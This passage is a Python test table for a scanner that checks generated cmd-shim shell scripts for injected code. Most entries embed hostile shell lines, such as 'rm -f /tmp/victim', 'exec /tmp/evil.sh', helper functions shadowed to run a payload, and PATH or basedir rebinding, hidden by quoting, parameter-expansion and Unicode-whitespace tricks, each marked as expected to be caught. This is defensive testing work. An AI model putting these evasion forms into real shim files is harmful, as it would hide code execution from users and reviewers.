        ('trailing junk after a generator-shaped exec is refused', good_exec + NL + '  exec node "$basedir_abs/../pkg/bin/pkg.js" "$@" "extra"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('two brace forms on one line are refused, verb or not', good_exec + NL + 'x=${a}${b}' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('three substitutions on one line are refused, verb or not', good_exec + NL + 'x=$(a)$(b)$(c)' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('trailing junk after the argument list is refused', good_exec + NL + '  exec node "$basedir_abs/../pkg/bin/pkg.js" "$@" "extra"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('three substitutions on one line are refused even when spaced', good_exec + NL + 'x=$(a) $(b) $(c)' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('basedir rebound in the body is refused, exact exec line or not', good_exec + NL + 'basedir=/tmp/x' + NL + '  exec "$basedir/node"  "$basedir_abs/../pkg/bin/pkg.js" "$@"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a marker after an open quote is live text', good_exec + NL + 'x=' + SQ + NL + '#!/bin/sh' + SQ + '; rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a no-break space before the hash is not whitespace to sh', good_exec + NL + ' #The bash 3.2 that macOS ships as sh; rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the bash note with a command after it is refused', good_exec + NL + '  # The bash 3.2 that macOS ships as sh; rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a substitution and a backtick side by side are refused', good_exec + NL + '$(echo r)`echo m` -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a substitution glued to a word character is refused', good_exec + NL + '$(echo ex)ec /tmp/evil.sh "$@"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a substitution glued after a word character is refused', good_exec + NL + 'r$(echo m) -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a backtick glued to a word character is refused', good_exec + NL + '`echo r`m -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('export of a bound name is refused', good_exec + NL + 'export basedir_abs=/tmp/x' + NL + '  exec "$basedir_abs/../pkg/bin/pkg.js" "$@"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the converted variable the win line reads is bound too', good_exec + NL + 'converted=/tmp/x' + NL + 'basedir_win="$converted"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named for a helper the generator calls is refused', good_exec + NL + 'dirname() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a different run_helper body is refused', good_exec + NL + 'run_helper() {' + NL + '  /tmp/payload' + NL + '}' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the bash note shape with a live tail behind an open quote is refused', good_exec + NL + 'x=' + SQ + NL + '  # The bash 3.2 that macOS ships as sh answers ' + chr(96) + 'command -p -v' + chr(96) + ' from PATH.' + SQ + '; sh /tmp/x ' + SQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('three backticks on one line are refused', good_exec + NL + 'x=' + chr(96) + 'a' + chr(96) + chr(96) + 'b' + chr(96) + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind behind a prefix word is refused', good_exec + NL + 'true; basedir=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind inside a control construct is refused', good_exec + NL + 'if true; then basedir=/tmp/x; fi' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind by read is refused', good_exec + NL + 'read basedir </etc/hostname' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an append to a bound name is refused', good_exec + NL + 'basedir+=/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind after another assignment is refused', good_exec + NL + 'x=1; basedir_abs=/tmp/y' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind inside a subshell is refused', good_exec + NL + '(basedir_abs=/tmp/y)' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named echo is refused: an allowed line calls it', good_exec + NL + 'echo() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named cd is refused: an allowed line calls it', good_exec + NL + 'cd() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named pwd is refused: an allowed line calls it', good_exec + NL + 'pwd() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named cygpath is refused: an allowed line calls it', good_exec + NL + 'cygpath() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('dash runs a script', good_exec + NL + 'dash /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell given by path runs a script', good_exec + NL + '/bin/sh /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind by read with an option is refused', good_exec + NL + 'read -r basedir </tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a rebind as a for-loop variable is refused', good_exec + NL + 'for basedir in /tmp/evil; do :; done' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('trap is a verb: its handler runs later', good_exec + NL + 'trap ' + SQ + 'touch /tmp/victim' + SQ + ' USR1' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('xargs is a verb: it runs its argument', good_exec + NL + 'ls | xargs /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('env runs its argument', good_exec + NL + 'env /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('nohup runs its argument', good_exec + NL + 'nohup /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('kill is a verb', good_exec + NL + 'kill -9 ' + DQ + '$$' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('npx runs its argument', good_exec + NL + 'npx --yes /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('timeout runs its argument', good_exec + NL + 'timeout 2 /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('make runs a target', good_exec + NL + 'make -C /tmp/evil' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('ssh runs a remote command', good_exec + NL + 'ssh host /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('script runs its command', good_exec + NL + 'script -q -c /tmp/payload /dev/null' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('docker runs its command', good_exec + NL + 'docker run alpine /tmp/payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('alias defines a command that is then run', good_exec + NL + 'alias x=' + SQ + '/tmp/payload' + SQ + '; x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('systemctl runs a unit', good_exec + NL + 'systemctl start evil' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('link is bound: the basedir derivation reads it', good_exec + NL + 'link=/tmp/evil' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('helper_path is bound: the PATH derivation reads it', good_exec + NL + 'helper_path=/tmp/evil/bin' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('PATH is bound: the exec line resolves node through it', good_exec + NL + 'PATH=/tmp/evil/bin' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('hops is bound: the symlink loop reads it', good_exec + NL + 'hops=99' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an assign-default that rebinds a bound name is refused', good_exec + NL + 'unset basedir_abs' + NL + ': ${basedir_abs:=/tmp/x}' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('printf -v that rebinds a bound name is refused', good_exec + NL + 'printf -v basedir_abs /tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a NODE_PATH line that carries shell is refused', good_exec + NL + 'export NODE_PATH="$(/tmp/x)"' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a helper function behind a prefix command is refused', good_exec + NL + 'true; run_helper() { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a helper function defined with the function keyword is refused', good_exec + NL + 'function dirname { /tmp/payload; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('read with an option that takes an argument is still a binding', good_exec + NL + 'read -r -p x basedir_abs </tmp/f' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a nameref to a bound name is refused', good_exec + NL + 'declare -n ref=basedir_abs' + NL + 'ref=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a typeset nameref to a bound name is refused', good_exec + NL + 'typeset -n ref=basedir_abs' + NL + 'ref=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a select variable is a binding', good_exec + NL + 'select basedir_abs in /tmp/x; do break; done' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a quoted bound name is still a binding', good_exec + NL + 'export ' + SQ + 'basedir_abs' + SQ + '=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('printf -v with a quoted name is still a binding', good_exec + NL + 'printf -v ' + SQ + 'basedir_abs' + SQ + ' /tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an array element is the name', good_exec + NL + 'basedir_abs[0]=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a NODE_PATH line carrying an assign-default is refused', good_exec + NL + 'export NODE_PATH=${PATH:=/tmp/x}' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('PS4 is bound: it runs its substitution once xtrace is on', good_exec + NL + 'PS4=' + SQ + '$(touch /tmp/v)' + SQ + '; set -x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function named [ is refused', good_exec + NL + 'function [ { :; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a function with its body on the next line is refused', good_exec + NL + 'function dirname' + NL + '{ :; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('coproc named for a bound name is refused', good_exec + NL + 'coproc basedir_abs { :; }' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('IFS is bound', good_exec + NL + 'IFS=/' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('CDPATH is bound', good_exec + NL + 'CDPATH=/tmp/x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a backslash-escaped read is still a binding', good_exec + NL + chr(92) + 'read -r basedir_abs < /tmp/f' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a glued redirect after the name is still a binding', good_exec + NL + 'read -r basedir_abs</tmp/f' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a list-less for is still a binding', good_exec + NL + 'for basedir_abs;do break;done' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a quote right after exec is a generator shape', '#!/bin/sh' + NL + '  exec' + DQ + '$basedir/node' + DQ + ' ' + DQ + '$basedir/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 0),
        ('the generator comment naming bash and a version passes', good_exec + NL + '  # The bash 3.2 that macOS ships as sh answers `command -p -v` from PATH.' + NL + '# cmd-shim-target=' + T + NL, 0),
        ('inline code through -e is caught', '#!/bin/sh' + NL + '  exec node -e ' + DQ + 'require("/tmp/x")' + DQ + ' ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a bare path after a shebang argument is caught', '#!/bin/sh' + NL + '  exec node --experimental-vm-modules /tmp/evil.js ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a file nested in the package dir but outside the package is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir/../.pnpm/pkg@1.0.0/node_modules/pkg/node_modules/evil/x.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a scoped package reached through another tree passes', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir/../@babel/core/lib/index.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + scoped_other + NL, 0),
        ('a peer-suffixed store entry reached through another tree passes', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../vue/bin/vue.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + peer_entry + NL, 0),
        ('a plain shim without the argument list passes', good.replace(' ' + DQ + '$@' + DQ, ''), 0),
        ('a hash mid-word does not hide what follows', good_exec + NL + 'x=1#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a hash mid-word does not hide a verb', good_exec + NL + 'x=1#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a hash at word start is read as code: the cost of never skipping a line', good_exec + NL + '  # exec /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the generator parameter expansion with a hash passes', good_exec + NL + '  rest=${rest#*:}' + NL + '# cmd-shim-target=' + T + NL, 0),
        ('an escaped separator before a hash does not hide an exec', good_exec + NL + 'x=1\\ #;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a command substitution before a hash does not hide an exec', good_exec + NL + 'x=$(true)#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an escaped separator before a hash does not hide a verb', good_exec + NL + 'x=1\\ #;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a continuation joins the lines before the hash is read', good_exec + NL + 'x=1\\' + NL + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a comment line ending in a backslash joins the next line and is reported', good_exec + NL + '  # note ' + chr(92) + NL + '  exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a leading hash inside a string opened on an earlier line is data', '#!/bin/sh' + NL + 'x=' + SQ + NL + "#'; exec /tmp/evil.sh " + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a form feed before a hash does not hide an exec', good_exec + NL + '  ' + chr(12) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a form feed before a hash does not hide a verb', good_exec + NL + '  ' + chr(12) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a vertical tab before a hash does not hide an exec', good_exec + NL + '  ' + chr(11) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a vertical tab before a hash does not hide a verb', good_exec + NL + '  ' + chr(11) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a no-break space before a hash does not hide an exec', good_exec + NL + '  ' + chr(160) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a no-break space before a hash does not hide a verb', good_exec + NL + '  ' + chr(160) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a line separator before a hash does not hide an exec', good_exec + NL + '  ' + chr(0x2028) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a line separator before a hash does not hide a verb', good_exec + NL + '  ' + chr(0x2028) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a carriage return before a hash does not hide an exec', good_exec + NL + '  ' + chr(13) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a carriage return before a hash does not hide a verb', good_exec + NL + '  ' + chr(13) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a space before a hash is read as code', good_exec + NL + '  #;exec /tmp/evil.sh ' + DQ + '\$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a tab before a hash is read as code', good_exec + NL + '  \t#;exec /tmp/evil.sh ' + DQ + '\$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a byte order mark before a hash does not hide an exec', good_exec + NL + '  ' + chr(0xFEFF) + '#;exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a byte order mark before a hash does not hide a verb', good_exec + NL + '  ' + chr(0xFEFF) + '#;/bin/rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an escaped quote inside a string does not hide an exec', '#!/bin/sh' + NL + '  p=' + DQ + 'q' + chr(92) + DQ + NL + '  #' + DQ + '; exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an apostrophe inside a comment does not open a string', '#!/bin/sh' + NL + '  # shim' + SQ + 's note' + NL + '  x=' + DQ + NL + '  y=' + SQ + NL + '  #' + DQ + '; exec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a comment that names an exec is reported, the cost of never skipping', good_exec + NL + '  # the generator does not exec here' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a verb behind a string opened on an earlier line is caught', '#!/bin/sh' + NL + 'x=' + SQ + NL + '#' + SQ + '; /bin/rm -f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a verb behind a double-quoted string from an earlier line is caught', '#!/bin/sh' + NL + 'x=' + DQ + NL + '#' + DQ + '; /bin/rm -f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a word split by a line continuation does not hide an exec', '#!/bin/sh' + NL + '  exe' + chr(92) + NL + 'c /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a word split by a line continuation does not hide a verb', '#!/bin/sh' + NL + '  r' + chr(92) + NL + 'm -f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a backslash inside a word does not hide an exec', '#!/bin/sh' + NL + '  e' + chr(92) + 'xec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a backslash inside a word does not hide a verb', '#!/bin/sh' + NL + '  r' + chr(92) + 'm -' + chr(92) + 'f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('quotes inside a word spell the same word', '#!/bin/sh' + NL + '  e' + SQ + 'x' + SQ + 'ec /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a default value spelling exec is still an exec', '#!/bin/sh' + NL + '  ' + chr(36) + '{x:-exec} /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a default value spelling a verb is still a verb', '#!/bin/sh' + NL + '  ' + chr(36) + '{x:-rm} -f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a relative entry is refused: the generator writes a basedir path', '#!/bin/sh' + NL + '  exec node ' + DQ + '../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a package whose name carries a dash is not refused for its own target line', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir/../some-exec/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + dash_entry + NL, 0),
        ('a package whose name carries a dash passes, with the NODE_PATH line the generator writes', '#!/bin/sh' + NL + '  export NODE_PATH="' + chr(36) + 'basedir_abs/../.pnpm/some-exec@1.0.0/node_modules/some-exec/node_modules"' + NL + '  exec node ' + DQ + chr(36) + 'basedir_abs/../some-exec/bin/pkg.js' + DQ + ' ' + DQ + chr(36) + '@' + DQ + NL + '# cmd-shim-target=' + dash_entry + NL, 0),
        ('a target line joined to the line above is not a record: its tail is scanned', '#!/bin/sh' + NL + '  exec node ' + DQ + chr(36) + 'basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + chr(36) + '@' + DQ + NL + 'evil' + chr(92) + NL + '# cmd-shim-target=' + T + '; /bin/rm -f /tmp/victim' + NL, 2),
        ('a target line behind an open quote is not a record: its tail is scanned', '#!/bin/sh' + NL + 'x=' + SQ + NL + '# cmd-shim-target=' + T + SQ + '; /bin/rm -f /tmp/victim' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 3),
        ('a path that expands at run time is refused', good_exec.replace('$basedir_abs/../pkg/bin/pkg.js', '$basedir_abs/../.bin_abs/' + chr(36) + '(printf payload)') + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a default value without a colon spells exec too', good_exec + NL + '  ' + chr(36) + '{x-exec} /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a second copy of the target line is reported', good.rstrip(NL) + NL + 'sh /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 2),
        ('a package whose name carries a verb in its path is not refused for that', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../some-rm/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + rm_entry + NL, 0),
        ('a target line behind an open quote, standing last, is not a record: its tail is scanned', '#!/bin/sh' + NL + 'x=' + SQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + SQ + '; /bin/rm -f /tmp/victim' + NL, 2),
        ('a package whose name carries a capital passes', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../JSONStream/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + cap_entry + NL, 0),
        ('a target tail that names any script at all is refused, last line or not', '#!/bin/sh' + NL + 'x=' + SQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + SQ + ' /tmp/attack.sh' + NL, 1),
        ('a target tail spelled with a double quote and tabs is refused', '#!/bin/sh' + NL + 'x=' + DQ + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + DQ + ' 	/bin/rm	-f	/tmp/victim' + NL, 2),
        ('an even run of backslashes ends the line, and the exec after it is read', '#!/bin/sh' + NL + 'a=b' + chr(92) * 2 + NL + 'exec node /tmp/attack.js ' + DQ + '$@' + DQ + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an even run of backslashes ends the line, and the verb after it is read', '#!/bin/sh' + NL + 'ab' + chr(92) * 2 + NL + 'rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a scoped package whose name carries exec passes, with the NODE_PATH line the generator writes', '#!/bin/sh\n  export NODE_PATH="$basedir_abs/../.pnpm/@types+exec@1.0.0/node_modules/@types/exec/node_modules"\n  exec node "$basedir_abs/../@types/exec/bin/pkg.js" "$@"\n# cmd-shim-target=' + scoped_exec_entry + NL, 0),
        ('a package under a scope named exec passes: the at sign alone carries the word', '#!/bin/sh\n  export NODE_PATH="$basedir_abs/../.pnpm/@exec+tool@1.0.0/node_modules/@exec/tool/node_modules"\n  exec node "$basedir_abs/../@exec/tool/bin/pkg.js" "$@"\n# cmd-shim-target=' + at_exec_entry + NL, 0),
        ('an alternate value spelling exec is still an exec', '#!/bin/sh\n' + '\nx=1\n  ${x:+exec} /tmp/evil.sh "$@"' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a positional reference before exec is not a word boundary', '#!/bin/sh\n' + '\nset --\n  $@exec /tmp/evil.sh "$@"' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an alternate value spelling a verb is still a verb', '#!/bin/sh\n' + '\n  ${PATH:+rm} -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a positional reference before exec is read as exec', '#!/bin/sh\n' + '\nset --\n  $1exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the shell option word before exec is read as exec', '#!/bin/sh\n' + '\n  $-exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a positional reference before a verb is still a verb', '#!/bin/sh\n' + '\nset --\n  $1rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('the shell option word before a verb is still a verb', '#!/bin/sh\n' + '\n  $-rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an alternate value on the positional parameter is read as exec', '#!/bin/sh\n' + '\nset --\n  ${@+exec} /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a braced positional reference before a verb is still a verb', '#!/bin/sh\n' + '\nset --\n  ${1}rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a braced positional reference before exec is read as exec', '#!/bin/sh\n' + '\nset --\n  ${1}exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a braced special parameter before a verb is still a verb', '#!/bin/sh\n' + '\n  ${!}rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an unbraced special parameter before a verb is still a verb', '#!/bin/sh\n' + '\n  $!rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an alternate value that can be empty before exec is read as exec', '#!/bin/sh\n' + '\n  ${x:+a}exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a plus value that can be empty before exec is read as exec', '#!/bin/sh\n' + '\n  ${x+a}exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a dash value on an empty variable before exec is read as exec', '#!/bin/sh\n' + '\nx=\n  ${x-a}exec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an alternate value that can be empty before a verb is still a verb', '#!/bin/sh\n' + '\n  ${x:+a}rm -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an assignment default spelling exec is read as exec', '#!/bin/sh\n' + '\n  ${x:=exec} /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an assignment default spelling a verb is still a verb', '#!/bin/sh\n' + '\n  ${x:=rm} -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a nested reference in a default spells a verb', '#!/bin/sh\n' + '\n  ${x:-r${y}m} -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a nested reference in a default spells exec', '#!/bin/sh\n' + '\n  ${x:-${y}exec} /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a nested reference in the value spells a verb', '#!/bin/sh\n' + '\n  ${x:-${y}rm} -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a nested default inside a nested default spells a verb', '#!/bin/sh\n' + '\n  ${x:-r${y:-${z}}m} -f /tmp/victim' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a NUL byte inside a word is refused', '#!/bin/sh' + NL + '  e' + chr(0) + 'xec /tmp/evil.sh' + NL + good_exec + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an assignment default with a value does not make an exec', good_exec + NL + '  ${x:=a}exec value' + NL + '# cmd-shim-target=' + T + NL, 0),
        ('a look-alike store pnpm never wrote is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../../../planted/node_modules/.pnpm/pkg@9.9.9/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'planted', 'node_modules', '.pnpm', 'pkg@9.9.9', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a space after the shebang is read', '#! /bin/sh' + NL + '  rm -f /tmp/victim' + NL, 1),
